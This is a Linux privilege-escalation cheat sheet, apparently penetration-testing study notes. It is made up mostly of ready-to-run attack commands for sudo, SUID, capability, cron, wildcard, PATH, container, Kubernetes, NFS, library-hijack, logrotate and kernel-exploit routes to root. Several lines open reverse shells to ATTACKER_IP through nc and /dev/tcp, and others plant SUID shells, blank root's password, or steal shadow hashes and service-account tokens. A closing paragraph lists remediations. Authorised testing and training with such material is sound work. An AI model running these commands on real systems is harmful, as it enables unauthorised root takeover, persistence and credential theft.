---
tool: Linux privilege escalation
slug: linux-privesc
kind: technique
stages: [post-compromise]
group: privesc
order: 30
targets: [linux]
category: Local root on Linux
platforms: [linux]
services: []
ports: []
tags: [privilege-escalation, enumeration, sudo, suid, cron, capabilities, kernel, ssh-keys, writable-files, path, gtfobins, wildcard, restricted-shell, rbash, credential-hunting, strace, lxd, docker, groups, ld-preload, kubernetes, kubelet, docker-socket, container-escape, logrotate, race-condition, symlink, nfs, shared-object, runpath, python-hijacking, pythonpath, tmux, traffic-capture, pkexec, polkit, netfilter, dirtypipe, lynis, hardening]
attack: [T1548.001, T1068, T1053.003, T1574.007, T1552.001, T1083, T1548.003, T1611, T1610, T1613, T1574.006, T1040]
summary: The checks that turn a user shell into root: sudo rights, SUID binaries, cron jobs, capabilities, writable files and PATH. Run the enumeration, then exploit the one good finding.
references:
  - GTFOBins | https://gtfobins.github.io/
  - HackTricks Linux privesc | https://hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html
---

## Enumerate the environment

Enumeration is the whole game: the exploit is usually just the one misconfiguration the enumeration turned up. Run [linPEAS](/cpts/#tool-peass) to sweep everything and read the red/yellow first, but know the manual checks too — a tool that fails to land, or a nuance it misses, is common. Work top to bottom and note everything down.

### Orient (the first thirty seconds)

```bash
whoami; id; hostname                 # who am I, my groups, and what does the name hint at
sudo -l                              # can I run anything as root? often the fastest win -> sudo su
ip a; route -n; arp -a               # my subnet, other reachable networks, hosts recently contacted
cat /etc/resolv.conf; cat /etc/hosts # an internal DNS server = a way into AD; /etc/hosts names other targets
w; lastlog                           # who is on the box now, and who logs in often (= a busy, messier host)
```

### System, kernel and PATH

```bash
cat /etc/os-release                  # distro + version -> available tooling and public exploits
uname -a                             # kernel version -> known kernel exploits (can crash a box: use with care)
echo $PATH                           # a writable or relative entry here can be hijacked (see Common wins)
env                                  # secrets sometimes sit straight in environment variables
cat /etc/shells                      # valid login shells; note tmux/screen and flag outdated ones
```

### Installed software, versions and GTFOBins

An old package or a vulnerable `sudo` is a ready-made exploit; a legitimate binary on [GTFOBins](https://gtfobins.github.io/) is a ready-made escape. Inventory what is installed, then check the versions and names against both.

```bash
sudo -V                              # sudo version -> Baron Samedit (CVE-2021-3156) and friends
apt list --installed 2>/dev/null | cut -d/ -f1 > pkgs.list   # (or: dpkg -l / rpm -qa) a list to grep
ls -la /bin /usr/bin /usr/sbin       # standalone binaries that were dropped in, not packaged
# which installed binaries have a GTFOBins entry? (official API is on github.io, not .org):
for b in $(curl -s https://gtfobins.github.io/api.json | jq -r 'keys[]'); do grep -qx "$b" pkgs.list && echo "GTFO: $b"; done
```

Also note language interpreters and offensive tooling already on the box — `python`/`perl`/`ruby`, `nc`, `nmap`, `tcpdump`, `gcc` — they decide which reverse shells, exploits and file transfers you can run locally. `strace ping -c1 TARGET` can expose how a setuid or privileged helper reads files, tokens or credentials at runtime.

### Users, groups and hashes

```bash
cat /etc/passwd                      # every account; a hash in field 2 (not "x") is crackable offline
grep 'sh$' /etc/passwd               # who actually has a login shell
cat /etc/group; getent group sudo    # group membership — look at sudo, adm, docker, lxd, disk
cat /etc/shadow                      # if readable: all password hashes -> crack offline
```

Identify a hash by its prefix before cracking: `$1$` MD5crypt, `$5$` SHA-256, `$6$` SHA-512, `$2a$` bcrypt, `$7$` scrypt, `$y$` yescrypt, `$argon2$` Argon2.

### Homes, SSH keys, history and configs

```bash
ls -la /home/*                       # are other users' home directories readable?
history; find / -type f \( -name '*_hist' -o -name '*_history' \) 2>/dev/null   # passwords typed as args, git, cron hints
ls -la ~/.ssh; cat ~/.ssh/known_hosts; find / -name 'id_*' 2>/dev/null          # private keys + the hosts they reach
grep -rniE 'password|passwd|cred|secret|api[_-]?key' /etc /var/www /opt /home 2>/dev/null  # creds in configs
find / ! -path '*/proc/*' \( -name '*.conf' -o -name '*.config' -o -name '*.sh' -o -name '*.bak' \) -readable 2>/dev/null   # config/script/backup hunt
```

Reuse any password you recover against **every** account (`su - user`) — password re-use is rife. The web root under `/var/www` and service config/backup files are prime spots: a WordPress `wp-config.php`, a Tomcat `tomcat-users.xml` (check its `.bak` too) or a similar connection string hands you database, manager or reused credentials — pivot those into the app ([common apps](/cpts/#tool-common-apps)) or straight to another account. A readable config can leak secrets even when you cannot list the directory it sits in.

### Processes, services and jobs

```bash
ps aux | grep root                   # services running AS ROOT are the high-value targets
ps au                                # terminal-attached processes: who else is logged in, doing what
cat /etc/crontab; ls -la /etc/cron.* /etc/cron.d 2>/dev/null   # scheduled jobs (see PATH abuse + wildcard abuse)
```

Cron jobs you cannot see in `/etc/crontab` still show their effect in file timestamps — a file that updates every minute is a job firing. Catch the exact command and its user without root by watching `/proc` with [pspy](/cpts/#tool-pspy); a writable script, a relative path or an unquoted wildcard in what it runs is a direct route to root.

### Drives, mounts and the wider filesystem

```bash
lsblk; df -h                         # block devices and mounted filesystems
mount; cat /etc/fstab                # what's mounted + the config; grep fstab for credentials
find / -type f -name '.*' 2>/dev/null                  # hidden files anywhere on disk
ls -la /tmp /var/tmp /dev/shm                          # world-writable scratch space, sometimes loot
```

An **unmounted** filesystem in `fstab` you could mount as root, or sensitive data on an extra drive, is a classic lead.

### Defences in place

Before making noise, note what is watching: `ufw`/`iptables`, AppArmor, SELinux, Fail2ban, Snort, Exec Shield. You often cannot read their config as a low-priv user, but knowing they exist saves wasted effort.

### Writable files and directories (the bridge to exploitation)

```bash
find / -path /proc -prune -o -type d -perm -o+w 2>/dev/null   # world-writable DIRS: tool drops, cron targets
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null   # world-writable FILES: a script root runs?
```

A world-writable script that a root cron job executes, or a writable `/etc/passwd`, is a direct path to root — see **Common wins**.

## Common wins

```bash
# sudo entry with a GTFOBins escape
sudo -l            # e.g. (root) NOPASSWD: /usr/bin/find
sudo find . -exec /bin/sh \; -quit
# SUID GTFOBins binary
/usr/bin/base64 /etc/shadow | base64 -d   # read as root via a SUID base64
# Writable cron script that runs as root
echo 'cp /bin/bash /tmp/rb; chmod 4777 /tmp/rb' >> /path/writable.sh
# PATH hijack: a script calls a binary by name, and you control an earlier PATH dir
# Writable /etc/passwd: add a root user with a known password
openssl passwd -1 -salt x pass            # -> put root:$1$...:0:0:/root:/bin/bash
```

## Sudo rights abuse

`sudo -l` is the first thing to run on any shell — it lists what you may run as root (or another user), and `NOPASSWD` entries show without a password. Each entry escalates three ways:

```bash
sudo -l            # (root) NOPASSWD: /usr/sbin/tcpdump   <- what can I run, and as whom?
```

- **A GTFOBins escape** — most allowed binaries can spawn a shell or run a command outright: `sudo vim -c ':!/bin/sh'`, `sudo awk 'BEGIN{system("/bin/sh")}'`, `sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh`. A binary that opens a pager escapes the same way — `sudo busctl`, then `!/bin/sh`. Look up whatever you are granted.
- **A command-running flag on an otherwise innocent tool** — `tcpdump`'s `-z` runs a script on each rotation, as root:

```bash
printf '#!/bin/sh\nrm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 443 >/tmp/f\n' > /tmp/.x && chmod +x /tmp/.x
sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z /tmp/.x -Z root   # fires /tmp/.x as root -> reverse shell
```

- **A relative path in the rule** — if the rule names `cat` not `/bin/cat`, combine it with **PATH abuse** (below): drop a malicious `cat` in a directory you control, then run the sudo command.
- **A known sudo CVE** — on sudo < 1.8.28 any allowed command runs as root through the policy bypass `sudo -u#-1 <cmd>` (CVE-2019-14287: the user ID `-1` wraps to `0`). Independently, sudo ≤ 1.9.5p2 falls to Baron Samedit (CVE-2021-3156) and `pkexec` to PwnKit (CVE-2021-4034) — neither needs a sudo rule (see **Vulnerable service versions**).

Check `env_keep` in the `sudo -l` header too: if `LD_PRELOAD` or `LD_LIBRARY_PATH` survives, you can load your own shared object into an allowed command — see **Shared library hijacking**. Likewise a `python3` sudo rule hands you **Python library hijacking**. Always give binaries their absolute path in sudoers and grant rights sparingly — the opposite is what you are hunting for.

## SUID/SGID and capabilities, in depth

The SUID bit runs a binary as its owner (often root); SGID does the same for the group. Enumerate both, plus file capabilities, and the custom or unusual ones are the promising leads, not the distro defaults (`passwd`, `ping`, `sudo`).

```bash
find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null   # SUID, with detail
find / -perm -2000 -type f -exec ls -la {} \; 2>/dev/null   # SGID
find / -perm -u=s -o -perm -g=s -type f 2>/dev/null         # both in one sweep
getcap -r / 2>/dev/null                                     # file capabilities
```

Look each binary up on GTFOBins for the SUID escape, and keep the `-p` flag so the shell holds the elevated UID:

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit        # SUID find -> root shell (-p!)
./suidbash -p                                     # SUID bash
cp --no-preserve=mode ... # write primitive via SUID cp
```

Capabilities are root's powers split into units a binary can hold without full SUID. Read the value suffix: `+ep` (effective + permitted) is the exploitable form. `cap_setuid` on an interpreter is instant root; `cap_dac_read_search` reads any file (e.g. `/etc/shadow`); `cap_dac_override` writes any file.

```bash
find /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin -type f -exec getcap {} \; 2>/dev/null   # caps in the usual dirs
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'   # cap_setuid+ep -> root shell
# cap_dac_override on an editor -> blank root's password field in /etc/passwd, then su with no password:
echo -e ':%s/^root:[^:]*:/root::/\nwq!' | /usr/bin/vim.basic -es /etc/passwd && su root
```

GTFOBins has the full capability, SUID and sudo reference tables.

## Privileged group membership

Some groups (check `id`) are effectively root — a container manager or raw disk access is a password-free route to the host filesystem:

- **`docker`** — mount the host into a container you control: `docker run -v /:/mnt -it alpine chroot /mnt sh` is a root shell on the host (or read `/mnt/etc/shadow`, drop an SSH key).
- **`lxd` / `lxc`** — import any image, launch it **privileged** with the host disk mounted, and the container's root is the host's root:

```bash
lxc image import ./alpine.tar.gz --alias r00t              # (run lxd init once; defaults are fine)
lxc init r00t p -c security.privileged=true                # privileged = no UID mapping -> container root = host root
lxc config device add p hostdisk disk source=/ path=/mnt/root recursive=true
lxc start p && lxc exec p /bin/sh                          # /mnt/root is the whole host filesystem, writable as root
```

- **`disk`** — full access to block devices in `/dev`; `debugfs /dev/sda1` reads and writes the entire filesystem (grab `/etc/shadow`, add a user).
- **`adm`** — read everything in `/var/log`; not root, but a rich source of leaked credentials and a map of what runs when.

## Container and orchestrator escapes

The group checks above are for a user *on the host*. You also escape when you are *inside* a container, or can reach the daemon or API that controls one:

- **A host directory bind-mounted into the container.** Enumerate for non-standard mounts (`/hostsystem`, `/mnt`, `/host`); a mounted home or `/` hands you the host's SSH keys and config outright:

```bash
ls -la / ; cat /hostsystem/home/*/.ssh/id_rsa    # loot a host private key -> ssh user@HOST -i key
```

- **A reachable Docker socket.** A writable `/var/run/docker.sock`, or a `docker.sock` left inside the container, is full control of the daemon — tell it to run a new privileged container that mounts the host root, then `chroot` in as root (upload a static `docker` binary first if none is present — see [file transfer](/cpts/#tool-file-transfer)):

```bash
docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it --privileged ubuntu chroot /mnt bash   # -> host root
docker -H unix:///app/docker.sock ps                 # inside a container: list images, reuse one to escape
```

- **An exposed Kubernetes kubelet.** The kubelet API on `10250` often allows anonymous access; list pods, run commands in them (frequently root inside the pod), then steal the pod's service-account token and CA to talk to the cluster:

```bash
kubeletctl -i --server HOST pods                     # list pods (or: curl -sk https://HOST:10250/pods | jq)
kubeletctl -i --server HOST exec "id" -p <pod> -c <container>                 # RCE in a pod, often uid=0
kubeletctl -i --server HOST exec "cat /var/run/secrets/kubernetes.io/serviceaccount/token" -p <pod> -c <container>
```

If that token can create pods (`kubectl --token=$T --certificate-authority=ca.crt --server=https://HOST:6443 auth can-i --list`), apply a pod that `hostPath`-mounts `/` — the container then reads and writes the node's filesystem as root:

```yaml
spec:
  containers: [{name: p, image: nginx, volumeMounts: [{mountPath: /host, name: h}]}]
  volumes: [{name: h, hostPath: {path: /}}]
```

## PATH abuse

`$PATH` is the ordered list of directories the shell searches when you run a command by name alone (`cat`, not `/bin/cat`). It becomes a root path two ways:

- **A writable directory that sits early in a privileged process's PATH.** If a root cron job or SUID wrapper calls a helper unqualified (`conncheck`, not `/usr/sbin/conncheck`) and you can write to a directory searched before the real one, drop your own `conncheck` there and it runs as root.
- **You control the PATH a privileged process reads, and `.` is on it.** Prepend the current directory and a file you placed wins over the system binary.

```bash
echo $PATH                              # read the search order; spot a writable or relative (.) entry
export PATH=.:$PATH                     # prepend the CWD — only helps a process whose PATH you influence
echo 'cp /bin/bash /tmp/rb; chmod 4777 /tmp/rb' > ls && chmod +x ls   # a fake "ls" run as root -> SUID bash
```

The check that pays off: find a directory you can write to that lies in the PATH of something running as root, then plant a binary named exactly like one it calls without a full path.

## Cron job abuse

Cron runs scheduled jobs, often as root, and the usual weak link is a **world-writable script a root job executes** — you may not be able to read root's crontab, but its effect is visible. Spot the job, confirm its command and user, then make it run your payload:

```bash
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null   # a world-writable *.sh under /opt, /dmz-backups, ...
ls -la /dmz-backups/                                          # files appearing on a fixed interval = a job firing
./pspy64 -pf -i 1000                                          # watch /proc: the exact command, its UID and cadence
```

Once [pspy](/cpts/#tool-pspy) shows a root-owned script you can write to, **back it up first**, then append a reverse shell *after* the existing commands (so the job still succeeds) and catch it within one interval:

```bash
cp backup.sh /tmp/backup.sh.bak
echo 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1' >> backup.sh   # runs as root on the next tick
```

A misread schedule — `*/3 * * * *` (every three minutes) where the admin meant `0 */3` (every three hours) — means you often wait only minutes. If the job runs a command over an unquoted `*`, use **Wildcard abuse** below instead.

## Wildcard abuse (cron + tar)

When a privileged script runs a command with an unquoted `*`, the shell expands the wildcard to the filenames in that directory **before** the command sees them — so a file whose *name* is an option is parsed as a flag, not as data. The classic is a backup job like `tar -zcf backup.tar.gz *`, because `tar`'s `--checkpoint-action=exec=` runs an arbitrary command:

```bash
# inside the directory a root cron job archives with "tar ... *":
echo 'cp /bin/bash /tmp/rb; chmod 4777 /tmp/rb' > runme.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh runme.sh'
# next time the job fires, tar reads those names as options and runs runme.sh as root -> /tmp/rb -p
```

The same idea drives other tools over a writable wildcard directory: `chown`/`chmod --reference=file` (clone another file's owner/mode), `rsync -e`, `7z`/`zip` listfiles, and more. Pair it with [pspy](/cpts/#tool-pspy) to confirm the job, its wildcard and its user first.

## Vulnerable service versions

A privileged service or SUID program pinned at a known-bad version is a ready-made exploit. Record versions during enumeration and search for a public PoC rather than reinventing one: a SUID `screen-4.5.0` (an `ld.so.preload` overwrite), `pkexec` (PwnKit, CVE-2021-4034), `sudo` < 1.9.5p2 (Baron Samedit, CVE-2021-3156) and the running kernel are the usual suspects.

```bash
screen -v; pkexec --version; sudo -V | head -1               # pin the exact versions
searchsploit <service> <version>                             # find a matching public exploit
```

`logrotate` has its own twist on this — a root-level race condition exploited with logrotten; see **Logrotate race condition** below.

Prefer a configuration win over a memory-corruption or kernel exploit, which can crash the host — see [searchsploit](/cpts/#tool-searchsploit) and [linux-exploit-suggester](/cpts/#tool-linux-exploit-suggester).

## Logrotate race condition (logrotten)

`logrotate` (≤ 3.15.1 — including 3.8.6, 3.11.0, 3.15.0 and 3.18.0) rotates logs as root, and there is a race between it **renaming the log's directory** and **creating the fresh log file**. Win that window by swapping the directory for a symlink, and logrotate writes the new, root-owned file wherever the symlink points — a write-what-where as root. The [logrotten](https://github.com/whotwagner/logrotten) PoC automates the race. You need: a log file (or its parent directory) you can write to, logrotate running as root, and a `create`/`compress`/`copy` directive in its config.

```bash
logrotate --version                     # <= 3.15.1 is vulnerable
find /var/log /home -name '*.log' -writable 2>/dev/null   # a log you can write = a rotation you can race
gcc logrotten.c -o logrotten            # build the PoC (fetch logrotten.c from the repo first)
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > payloadfile   # payload: a SUID bash (or a reverse shell)
./logrotten -p payloadfile /home/user/backups/access.log &        # arm the race (-c for a compressed log, -t DIR for a custom target)
cp access.log.1 access.log              # trigger a rotation (or: echo x >> access.log / touch it / sudo logrotate -f)
```

By default logrotten lands the payload in `/etc/bash_completion.d/`, which root's shell sources on the next login — so wait for `Done!`, let a root session fire it, then `/tmp/bash -p` for a root shell. Tune `-s <secs>` (sleep before writing) and raise priority with `nice -n -20` if the race is tight; it is harder to win inside a container or on LVM, so retry.

## Kernel exploits

An out-of-date kernel is sometimes the simplest root: a public PoC you download, compile and run. Fingerprint the kernel and distro, then search — but treat this as a **last resort**, because a failed kernel exploit can panic the box.

```bash
uname -a; cat /etc/os-release           # kernel release + distro -> the search terms
searchsploit linux kernel <version>     # or Google "<kernel version> exploit"
```

Dirty COW (CVE-2016-5195), DirtyPipe (CVE-2022-0847, write to any readable file — overwrite `/etc/passwd` or hijack a SUID binary) and the Netfilter / `nf_tables` use-after-frees (CVE-2021-22555, CVE-2022-25636, CVE-2023-32233) are the well-known examples; [linux-exploit-suggester](/cpts/#tool-linux-exploit-suggester) maps a kernel to candidate exploits. Compile on a matching kernel where you can (`gcc exploit.c -o x`), confirm the version really is in range, and exhaust the configuration wins above first — these are the ones most likely to panic the box.

## NFS no_root_squash

An NFS export shared with `no_root_squash` trusts a *remote* root user as local root — so from a box where you are root (your attack VM), write a root-owned SUID binary onto the share, then run it as your low-priv user on the target:

```bash
showmount -e TARGET                     # list exports; also read /etc/exports (look for no_root_squash)
# on your attack box, as root:
printf 'int main(){setuid(0);setgid(0);system("/bin/bash");}' > s.c && gcc s.c -o shell
mount -t nfs TARGET:/var/nfs/general /mnt && cp shell /mnt && chmod u+s /mnt/shell
# back on the target, as the low-priv user:
/var/nfs/general/shell -p               # SUID-root binary on the share -> root shell
```

`root_squash` (the safe default) remaps remote root to `nobody` and defeats this — `no_root_squash` is the misconfiguration you are hunting for.

## Shared library hijacking

A dynamically linked binary loads `.so` libraries at run time; control one that a *privileged* binary loads and your code runs with its privileges. `ldd <binary>` lists what it loads. Three angles:

- **`LD_PRELOAD` via sudo** — if `sudo -l` shows `env_keep+=LD_PRELOAD`, a shared object with an `_init()` that drops a shell loads before any allowed command, even a non-GTFOBins one like `apache2 restart`:

```bash
echo 'void _init(){unsetenv("LD_PRELOAD");setgid(0);setuid(0);system("/bin/bash");}' > r.c
gcc -fPIC -shared -o /tmp/r.so r.c -nostartfiles
sudo LD_PRELOAD=/tmp/r.so /usr/sbin/apache2 restart     # -> root shell
```

- **Writable `RUNPATH` (shared-object hijack)** — a SUID binary that loads a non-standard library from a writable directory. `readelf -d ./bin | grep PATH` shows the `RUNPATH`; find the symbol it needs (run it and read the `undefined symbol` error), then compile a `.so` exporting that function:

```bash
ldd ./payroll; readelf -d ./payroll | grep PATH        # libshared.so => /development (world-writable)
echo 'void dbquery(){setuid(0);system("/bin/sh -p");}' > s.c   # dbquery = the undefined symbol
gcc s.c -fPIC -shared -o /development/libshared.so && ./payroll   # -> root shell
```

- **`LD_LIBRARY_PATH`** — if sudo keeps it, point it at a directory holding your malicious copy of a library the command needs.

## Python library hijacking

When you can run a Python script as root (`sudo -l` shows `… python3 /path/script.py`), you do not need to write the script — redirect one of its `import`s to code you control. Three routes:

- **Writable module** — the file a function comes from is world-writable; insert `import os; os.system('...')` at the top of the imported function:

```bash
grep -rn "def virtual_memory" /usr/local/lib/python3*/dist-packages/psutil/   # locate the function's file
ls -l /usr/local/lib/python3.8/dist-packages/psutil/__init__.py              # is it writable by you?
```

- **Search-path hijack** — `python3 -c 'import sys;print("\n".join(sys.path))'` lists import dirs by priority; if a *higher*-priority dir is writable, drop a `psutil.py` there with a matching `virtual_memory()` and it shadows the real module.
- **`PYTHONPATH` via sudo SETENV** — if `sudo -l` shows `SETENV: … /usr/bin/python3`, point the import path at your own module: `sudo PYTHONPATH=/tmp /usr/bin/python3 /path/script.py`.

Linux ignores the SUID bit on interpreted scripts, so a SUID `.py` alone grants nothing — the escalation is the `sudo` right on the interpreter.

## Hijacking a tmux or screen session

A terminal multiplexer left running as root with a group-accessible socket is a free root shell: anyone in the socket's group can attach to the live session. Find the process, check the socket's group, and confirm you are in it:

```bash
ps aux | grep -E 'tmux|screen'          # a root-owned multiplexer?
ls -la /shareds                         # srw-rw---- root devs  <- attachable if you are in "devs"
id                                      # ... are you in that group?
tmux -S /shareds                        # attach -> you are in root's session   (screen: screen -x root/<sock>)
```

## Passive traffic capture

If `tcpdump` is present (sometimes via a capability or a sudo rule), sniff the wire for credentials the host sends in the clear — HTTP/FTP/POP/IMAP/telnet/SMTP logins, SNMP community strings, even Net-NTLMv2/Kerberos hashes to crack offline. Pull the credentials out of the capture with [net-creds](https://github.com/DanMcInerney/net-creds) or PCredz:

```bash
tcpdump -i any -w /tmp/cap.pcap         # capture (see packet capture); then: net-creds -p /tmp/cap.pcap
```

See [packet capture](/cpts/#tool-packet-capture) for the capture mechanics and filters.

## Escaping a restricted shell

A restricted shell (`rbash`, `rksh`, `rzsh`, or a shell started `-r`) blocks `cd`, reassigning `PATH`/`SHELL`, output redirection and running any command containing a `/` — a jail for limited accounts. You break out by reaching an unrestricted program from inside it:

- **A pager, editor or tool that shells out** — `vi`/`vim` (`:set shell=/bin/bash` then `:shell`, or `:!/bin/bash`), `less`/`man` (`!/bin/bash`), `awk 'BEGIN{system("/bin/bash")}'`, `find . -exec /bin/bash \;`, `ftp` then `!/bin/bash`. GTFOBins lists the break-out for each.
- **A language interpreter, if one is allowed** — `python3 -c 'import os;os.system("/bin/bash")'`, `perl -e 'exec "/bin/bash"'`.
- **Command injection / substitution into an allowed command** — if you may only run `ls <arg>`, smuggle a command through the argument: `ls -l $(/bin/bash)`, a backtick substitution, or chain with `;`/`|`/a shell function where the shell does not strip them.
- **Startup-file timing** — `bash -r`/`rbash` applies its limits only *after* reading startup files, so a writable `~/.bashrc` or `~/.bash_profile` can set you up an unrestricted environment before the jail closes.

Once out, repair the environment so the rest of your tooling works: `export PATH=/usr/bin:/bin`, `export SHELL=/bin/bash`, then upgrade to a full interactive [TTY](/cpts/#tool-shell-upgrade).

## Notes

Always check [GTFOBins](https://gtfobins.github.io/) for a sudo or SUID binary you find: it lists the exact escape. Prefer a config win (sudo, cron, SUID, capability) over a kernel exploit, which can crash the box. Confirm you are root (`id`) and note the exact path for the report.

For the report's remediation side, the fixes mirror the findings: patch the kernel, sudo and polkit; set absolute paths in every sudoers and cron entry; keep custom libraries, logs and credential files out of user-writable locations; drop unneeded SUID bits, packages and group memberships; and consider SELinux/AppArmor. [Lynis](https://github.com/CISOfy/lynis) (`lynis audit system`) baselines most of this automatically and gives each finding a control ID to cite.
